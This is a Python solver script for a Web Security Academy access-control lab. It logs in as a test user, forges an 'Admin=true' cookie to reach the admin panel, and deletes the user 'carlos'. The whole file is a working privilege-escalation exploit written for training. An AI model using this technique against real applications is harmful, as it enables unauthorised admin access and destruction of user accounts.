import requests
from urllib.parse import urljoin
from bs4 import BeautifulSoup

session = requests.Session()

base_url = input("Enter lab URL: ")
# base_url = "https://0ae6003d0310fb9d80ed3fbd002e00a3.web-security-academy.net"

login_endpoint = "login"

login_url = urljoin(base_url, login_endpoint)

response = session.get(login_url)

soup = BeautifulSoup(response.text, "html.parser")

csrf = soup.find("input", {"name": "csrf"})["value"]

data = {
    "username": "wiener",
    "password": "peter",
    "csrf": csrf
}
print("=" * 60)
print("Logging in as wiener")
response = session.post(login_url, data=data)
print(f"Status Code: {response.status_code}")

print("=" * 60)
print("Fetching cookies of wiener")
print(session.cookies.get_dict())

print("=" * 60)
print("Setting Admin to true")
session.cookies.set("Admin", "true")
print(session.cookies.get_dict())

print("=" * 60)
print("Getting the /admin URL")
response = session.get(urljoin(base_url, "admin"))
print(f"Status Code: {response.status_code}")

print("=" * 60)
response = session.get(urljoin(base_url, "admin"))

soup = BeautifulSoup(response.text, "html.parser")

link = soup.find(
    "a",
    href=lambda href: href and "username=carlos" in href
)

print("Getting carlos delete link: ")

if link:
    carlos_delete_link = link["href"]
    print(carlos_delete_link)

print("=" * 60)

response = session.get(urljoin(base_url, carlos_delete_link))

if "User deleted successfully!" in response.text:
    print("User deleted successfully")
else:
    print("User deletion failed")

response = session.get(base_url)
# print(response.text)
print("=" * 60)
if "Congratulations" in response.text:
    print("[+] Lab Solved!")
else:
    print("[!] Lab Not Solved")
print("=" * 60)